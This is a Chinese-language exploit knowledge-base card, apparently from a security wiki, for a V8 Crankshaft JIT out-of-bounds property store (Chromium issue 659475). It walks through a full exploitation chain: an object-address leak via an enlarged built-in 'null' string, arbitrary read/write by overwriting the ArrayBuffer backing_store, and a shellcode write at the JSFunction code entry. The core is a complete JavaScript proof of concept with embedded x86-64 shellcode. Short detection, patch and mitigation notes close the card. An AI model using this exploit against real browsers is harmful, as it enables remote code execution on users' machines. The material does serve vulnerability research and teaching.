---
id: binary-pwn-browser-v8-crankshaft-empty-fixed-array-property-store-oob-null-string-shellcode
title: V8 Crankshaft 属性存储越界写 empty_fixed_array 紧邻的内置 null 字符串：改 length 用 charCodeAt 泄露对象地址，把 ArrayBuffer 长度字段地址写进 hash 槽当伪 HeapNumber 指针覆写 backing_store 得任意读写，再改 JSFunction+0x38 code 入口写 shellcode
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-crankshaft-empty-properties-store-oob-null-string-charCodeat-backingstore-shellcode
tags:
- binary
- pwn
- browser
- v8
- chrome
- crankshaft
- jit
- oob
- empty-fixed-array
- internalized-string
- arraybuffer
- backing-store
- arbitrary-read-write
- shellcode
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1419
  verified_at: '2026-12-20T10:45:44+08:00'
  notes: 已对照原文及 16 张图核对：V8 5.2.0 (candidate) x64 复现环境（图 03/10）、empty_fixed_array 紧邻内置 null 字符串的堆布局、优化后属性存储的 Smi/非 Smi 语义、0x7000 改 length + charCodeAt 泄露、hash 槽伪 HeapNumber 指针写（0x..59d9+7=0x..59e0=backing_store）、JSFunction+0x38 code 入口与 shellcode 写入均与原文/截图一致，双精度位模式 0x0019000400007300 已用 Python 复核。核对修正（已同步 staging 草稿）：利用步骤 5 中把构造 double 位模式误写为 u2d，改为 d2u(hi,lo)（原文定义 int->double 为 d2u）。无 affected_versions（原文未声明版本区间），cve 为空（仅 bug 659475 链接）；非 DoS、无未打通措辞。未实际复现。
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-crankshaft-empty-fixed-array-property-store-oob-null-string-shellcode/
draft: false
kb_aliases:
- V8 Crankshaft 属性存储越界写 empty_fixed_array
- empty_fixed_array 紧邻的内置 null 字符串
- null 字符串长度改 0x7000 charCodeAt 泄露对象地址
- hash 字段当 HeapNumber 指针写
- ArrayBuffer length 字段地址写进 hash 槽
- JSFunction+0x38 code entry 写 shellcode
- Chromium issue 659475
---

## 一句话结论

在 Crankshaft 时代的 V8（原文复现环境 V8 5.2.0 x64）上，对没有自定义属性、`properties` 指向共享 `empty_fixed_array` 的全局对象（`new Set()` / `new Map()` / `new ArrayBuffer()`）做 `n.xyz = ...` 属性存储时，被 JIT 优化后的代码按字段偏移直接读写属性表越界槽位而不校验属性表长度；该版本的 `empty_fixed_array` 紧邻内置 internalized 字符串 `"null"`，四个属性槽恰好覆盖它的 map / hash / length / chars 字段。于是可把 length 改成 0x7000 后用 `new String(null).charCodeAt(i)` 越界读出对象地址；再把 ArrayBuffer 长度字段的带 tag 地址写进 hash 槽，令 `l.xyz1` 的双精度存储按 `[槽内容+7]` 落到 `backing_store` 上得到任意地址读写；最后读 JSFunction+0x38 的 code 入口并把 `backing_store` 指过去写入 shellcode，调用该函数即执行。

## 原理

- **漏洞位置（JIT 展开的属性存储）**：全局变量 `n` 存放在 PropertyCell 中（gdb 显示 `cell_type: ConstantType (StableMap)`），`Ctor()` 把它重建为 `new Set()`（或 Map / ArrayBuffer）。此时对象没有任何自定义属性，其 `properties` 字段指向引擎共享的只读空数组 `empty_fixed_array`（length=0）。`Check()` 被 Crankshaft 优化后，`n.xyz = ...` 被内联为：从 PropertyCell 取 n（`[PropertyCell+0xf]`）→ 取 n.properties（`[rax+0x7]`）→ 按 map 中该属性的字段偏移直接取槽（如 `[rax+0xf]`）→ 存储；全程不检查属性表实际长度、不再确认对象当前是否真有这些属性。文章结论：JIT 优化后会直接从 n 的自定义属性数组中按属性偏移取字段，而不做任何合法性校验。
- **越界槽落在内置 `"null"` 字符串上**：在该版本堆布局中，`empty_fixed_array`（map + length 共 0x10 字节）之后紧接着内置 internalized 字符串 `"null"`（再往后是 `"object"` 等）。以属性表带 tag 指针为基址，四个属性槽与 String 对象的字段一一对应（原文图 01 给出 String 布局：kMapOffset / kHashFieldOffset / kLengthOffset / chars）：
  - `n.xyz` → 槽 0（`+0xf`）→ `"null"` 的 map 指针（8 字节，指向前述 initial_string map）
  - `n.xyz1` → 槽 1 → hash 字段所在的 8 字节槽（低 32 位是 hash，如 `0x803b1506`）
  - `n.xyz2` → 槽 2 → length（Smi，0x...2260 处原值 `0x0000000400000000` = Smi(4)）
  - `n.xyz3` → 槽 3 → characters 字符数据区 chars[0:8]（原文称 value 字段，原值 `0xdeadbeed6c6c756e` = `"null"` + 0xdeadbeed 填充）
- **优化后存储的两套语义（关键）**：
  - **存 Smi**：用 `movl [槽+4], imm32` 直接写槽的高 32 位（64 位 V8 的 Smi 存为 `值 << 32`）。Smi 范围只有 [-2^31, 2^31-1]（最大 0x7fffffff），装不下堆地址，所以不能把指针当 Smi 直接写进槽。
  - **存非 Smi 的 number（double/HeapNumber）**：把槽内原有的 8 字节当作一个 HeapNumber 对象指针，把 8 字节数值写到 `[该指针 + 7]`（HeapNumber 的 value 偏移）。
  - **存对象**：把带 tag 的对象指针直接写入槽（8 字节）。
  - 由此，未构造时 `n.xyz = 0x826852f4`（超出 Smi 的 Number 常量，按 double 写出位模式 0x41e04d0a5e800000）会把“槽 0 内容（字符串 map 指针）+7”处的 map 字段改坏，随后 `parseInt('AAAAAAAA')` 访问损坏的字符串 map 即崩溃；把该值换成位模式恰为原 map 第二字 0x0019000400007300 的 double `3.4766863919152113e-308` 写回后 map 保持原样（原文 test 段写的 `3.4766863919133141e-308` 位模式为 0x0019000400006400，正式代码用的是 0x…7300 的那个值）。
- **越界读与地址泄露**：把槽 2（length）写成 Smi 0x7000 后，`"null"` 字符串声称长度为 0x7000，`new String(null).charCodeAt(i)` 就能越过 4 字节的 `"null"` 读后面的堆内存。先用槽 3 把 `ab = new ArrayBuffer(0x200)` 的对象指针写进 chars，再用 `str.charCodeAt(0..7)` 按小端逐字节拼出该对象的带 tag 地址（`charCodeAt(k) * 0x100^k`）。对 JSFunction 做同样操作（`Check(函数)`）即可泄漏函数对象地址。
- **任意地址写：hash 槽当伪 HeapNumber 指针**：
  1. `Check(String(null))` 把 `"null"` 字符串自身的带 tag 指针（例 `0x3817fa502251`）用对象存储写进槽 3（chars）。
  2. `Check2(addr)` 中 `m.xyz3 = addr`（addr 为 double，走非 Smi 路径）→ 读槽 3 内容（`"null"` 串指针）当 HeapNumber 指针，把 8 字节 addr 写到 `[串指针+7]` = 字符串对象 base+8 = 槽 1，即 hash 字段。于是 hash 槽内容可被换成任意 8 字节。
  3. ArrayBuffer 对象布局（原文图中 dump）：base+0x18 为 byte_length（`0x0000020000000000` = Smi(0x200)），base+0x20 为 backing_store。把“length 字段的带 tag 地址” = ab 带 tag 地址 + 0x18（例 `0x108ed87359d9`，length 字段本体在 0x…59d8）写进 hash 槽。
  4. `Check3(addr)` 中 `l.xyz1 = addr`（double）→ 读槽 1（hash）内容当 HeapNumber 指针，把 8 字节写到 `[hash 内容+7]` = `0x…59d9 + 7` = `0x…59e0` = backing_store。于是 `ab.backing_store` 变成任意 8 字节值。
  - 归纳：槽 1（hash）内容 = 写指针 P（带 tag），对 `l.xyz1` 赋 double 等价于 `*(u64*)(P+7) = double`；而槽 1 的内容又能借槽 3 的自指针写入。文章原话：“在 v8 里，只要你能修改 backingstore 的值，就可以进行任意地址读写”。
- **JSFunction 的 code 入口与 shellcode**：JSFunction 对象 +0x38 是 kCodeEntryOffset，直接指向 JIT 的 RWX 代码区（原文例：Function @0x108ed8735a00，`+0x38` 处 `0x16396d105e00`，对应 Code 对象 `0x16396d105da1`）。把 backing_store 设为泄漏到的 JSFunction 对象基址（去 tag，原文 `0x108ed8735a00`）后，`new Float64Array(ab)[7]`（7×8=0x38）读出的就是 code 入口；再把 backing_store 设为该入口，`new Uint32Array(ab)` 写入 shellcode，调用该函数即执行（原文弹出计算器）。

## 触发条件

- 目标为 Crankshaft 优化器时代的 V8（原文复现环境 `V8 version 5.2.0 (candidate) [sample shell]`，x64）；后续改用 TurboFan 的版本没有这条优化路径，不适用。
- 攻击者可执行 JS，能让一个全局变量反复指向无自定义属性的对象（`new Set()` / `new Map()` / `new ArrayBuffer()`），并对同一组属性名反复赋值，使 `Check` 类函数被 Crankshaft 优化。
- 该版本的 `empty_fixed_array` 在内存中紧邻内置 internalized 字符串 `"null"`（其后是 `"object"` 等），越界属性槽能命中字符串的 map/hash/length/chars。
- JIT 代码页可写可执行（RWX），且 JSFunction+0x38 直接保存 code 入口地址（该时代默认状态）。

## 利用步骤

1. 让 `Check` 被优化：`Ctor()` 里 `n = new Set()`，`Check()` 里 `n.xyz = <number>; ...`；循环 2000 次 `Ctor()` + 2000 次 `Check()`，再 `Ctor(); Check();` 让优化后的代码作用到新建的空属性对象上（首版 PoC 用 `n.xyz = 0x826852f4`，随后 `parseInt('AAAAAAAA')` 崩溃验证）。
2. 写“安全”越界值：`Check(ab)` 设 `n.xyz = 3.4766863919152113e-308`（位模式 = 原字符串 map 第二字）、`n.xyz1 = 0x0`、`n.xyz2 = 0x7000`（把 `"null"` 长度改成 0x7000）、`n.xyz3 = ab`（把 ab 对象指针写进 chars）。
3. 泄露地址：`var str = new String(null);` 用 `str.charCodeAt(0..7)` 小端拼出 `ab` 的带 tag 地址；对目标 JSFunction（原文 `evil_f`）调 `Check(evil_f)` 同法得函数地址。`ab 带 tag 地址 + 0x18` 即 length 字段的带 tag 地址（例 0x108ed87359d9）。
4. 种自指针：`Check(String(null))`，槽 3（chars）变为 `"null"` 字符串自身的带 tag 指针。
5. 写 hash 槽：`Ctor2(); Check2(ab_len_ptr_as_double)`（`m = new Map()`；`m.xyz3 = addr`，其中 addr 为 double 位模式 = ab 带 tag 地址 + 0x18，用 d2u(hi, lo) 由整数构造 double，不是 u2d），内存中可见槽 1（hash 字段）变成 0x…59d9（length 字段带 tag 地址）。
6. 改 backing_store：`Ctor3(); Check3(func_addr_as_double)`（`l = new ArrayBuffer()`；`l.xyz1 = addr`，addr = JSFunction 对象基址的 double 位模式），gdb 可见 `backing_store = 0x108ed8735a00`（被改成 Function 地址）。
7. 读 code 入口：`f64 = new Float64Array(ab); shellcode_addr_float = f64[7];` → 0x16396d105e00（JSFunction+0x38）。
8. 写 shellcode 并触发：`Check3(shellcode_addr_float)` 把 backing_store 指到 code 入口；`new Uint32Array(ab)` 写入 21 个 32 位 shellcode 字（execve `/usr/bin/xcalc`）；调用 `evil_f()` 即执行（原文截图弹出计算器）。

## PoC

```js
// 原文关键代码整理：n/m/l 为全局变量，Check/Check2/Check3 需先循环预热到 Crankshaft 优化
// int <-> double 位转换（同一 ArrayBuffer 上共享 Uint32Array/Float64Array，只是改字节解释）
function d2u(hi, lo) { var d = new Uint32Array(2); d[0] = lo; d[1] = hi; return new Float64Array(d.buffer)[0]; } // (hi,lo) -> double
function u2d(num)    { var f = new Float64Array(1); f[0] = num; var d = new Uint32Array(f.buffer); return d[1] * 0x100000000 + d[0]; } // double -> int

var ab = new ArrayBuffer(0x200);
var n, m, l;

function Ctor()  { n = new Set(); }
function Ctor2() { m = new Map(); }
function Ctor3() { l = new ArrayBuffer(); }

function Check(obj) {
    n.xyz  = 3.4766863919152113e-308; // = 0x0019000400007300，原 "null" 字符串 map 的第二个字
    n.xyz1 = 0x0;
    n.xyz2 = 0x7000;                  // 放大内置 "null" 字符串长度
    n.xyz3 = obj;                     // 对象指针写入 chars(value 字段)
}
function Check2(addr) {
    m.xyz  = 3.4766863919152113e-308;
    m.xyz1 = 0x0;
    m.xyz2 = 0x7000;
    m.xyz3 = addr;                    // 经 chars 槽(自指针)+7 写到字符串 +8：hash 字段 = addr
}
function Check3(addr) {
    l.xyz  = 3.4766863919152113e-308;
    l.xyz1 = addr;                    // 经 hash 槽内容+7 写到目标地址（backing_store / code 入口）
}

Ctor(); Check(ab);
var str = new String(null);
var ab_addr = str.charCodeAt(0) + str.charCodeAt(1)*0x100 + str.charCodeAt(2)*0x10000 +
              str.charCodeAt(3)*0x1000000 + str.charCodeAt(4)*0x100000000 +
              str.charCodeAt(5)*0x10000000000 + str.charCodeAt(6)*0x1000000000000 +
              str.charCodeAt(7)*0x100000000000000;
print("0x" + ab_addr.toString(16));

// 省略：同法 Check(evil_f) 泄漏 JSFunction 地址 func_addr
Check(String(null));                    // chars 槽 = "null" 字符串自身带 tag 指针
Ctor2(); Check2(/* double 位模式 = ab 带 tag 地址 + 0x18，即 length 字段带 tag 地址 */ ab_len_ptr_float);
Ctor3(); Check3(/* double 位模式 = JSFunction 对象基址（去 tag） */ func_addr_float); // ab.backing_store = func_addr
var f64 = new Float64Array(ab);
var shellcode_addr_float = f64[7];      // JSFunction+0x38 = code 入口（RWX JIT 页）
print("0x" + u2d(shellcode_addr_float).toString(16));
Check3(shellcode_addr_float);           // backing_store -> code 入口
var shellcode = new Uint32Array(ab);
shellcode[0]=0x90909090; shellcode[1]=0x90909090; shellcode[2]=0x782fb848;
shellcode[3]=0x636c6163; shellcode[4]=0x48500000; shellcode[5]=0x73752fb8;
shellcode[6]=0x69622f72; shellcode[7]=0x8948506e; shellcode[8]=0xc03148e7;
shellcode[9]=0x89485750; shellcode[10]=0xd23148e6; shellcode[11]=0x3ac0c748;
shellcode[12]=0x50000030; shellcode[13]=0x4944b848; shellcode[14]=0x414c5053;
shellcode[15]=0x48503d59; shellcode[16]=0x3148e289; shellcode[17]=0x485250c0;
shellcode[18]=0xc748e289; shellcode[19]=0x00003bc0; shellcode[20]=0x050f00;
evil_f();                               // 执行 shellcode（原文弹出计算器）
```

说明：`Check` 里 `n.xyz1 = 0x0` 对应的 Smi 写入只落在槽 1 的高 32 位，不破坏低 32 位的字符串 hash（原文首版 test 注释写作 “do not modify hash value”）；真正把任意 8 字节写进槽 1 依赖第 4、5 步的自指针 + 双精度存储路径。

## 变体与关联

- 关联：`[[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]`（V8 6.x 的完整链：越界 double 数组改相邻数组 length → elements 泄露对象地址 → 改 ArrayBuffer backing_store 任意读写 → JSFunction+0x38 取 RWX code 入口写 shellcode；与本卡后半段落点相同，入口不同）。
- 关联：`[[binary-pwn-browser-v8-onheap-float64array-backingstore-base-pointer-arb-rw]]`、`[[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]`（其它“改 TypedArray/ArrayBuffer 数据指针得任意读写”的路线）。
- 关联：`[[binary-pwn-browser-v8-array-oob-builtin-map-swap-addrof-fakeobj-backingstore-wasm-shellcode]]`、`[[binary-pwn-browser-v8-cve-2019-5782-arguments-length-shift-range-checkbounds-oob-arraybuffer-vtable-rop]]`（addrof/fakeobj + backing_store 类的其他 V8 入口）。
- 变体要点：本卡可复用的思路是“JIT 内联双精度属性存储会把槽内旧 8 字节当作 HeapNumber 指针，再在 `[旧值+7]` 写入 8 字节”——只要能通过越界槽把某个带 tag 地址塞进会被这种 store 读取的槽，该写路径就等价于 `*(u64*)(地址+7) = double`；原文利用 `empty_fixed_array` 相邻的内置字符串做“槽”，换成其它紧邻空属性表的对象同样可套。

## 检测与防御

- **修复**：上游修复对应 Chromium issue 659475 及 V8 提交 `2bd7464ec1efc9eb24a38f7400119a5f2257f6e6`（升级到包含修复的 V8/Chrome 版本即可阻断）；该缺陷依赖 Crankshaft 优化器，后续 V8 重写为 TurboFan 后这条优化路径不复存在。
- **检测（渲染器侧）**：页面脚本对全局对象反复赋值后，又对刚创建的“无属性”对象继续做属性存储（`new Set()` 后立刻 `obj.xyz = ...` 的循环）；对 `new String(null)` 调 `charCodeAt` 且下标 > 3（正常 `"null"` 长度仅 4）；用 `charCodeAt` 结果按 `0x100^k` 拼 64 位堆指针；渲染器在 `parseInt` 等字符串操作上崩溃（字符串 map 被写坏）可作崩溃指纹。
- **防御/缓解**：及时更新浏览器/V8；W^X（JIT 代码页不可写）会让“把 backing_store 指到 code 入口写 shellcode”的落点失效，需要另找控制流目标；对渲染进程启用沙箱/isolation 缩小单页利用面，CFI/ACG 等可增大篡改 code 入口的难度（该时代通常未启用）。
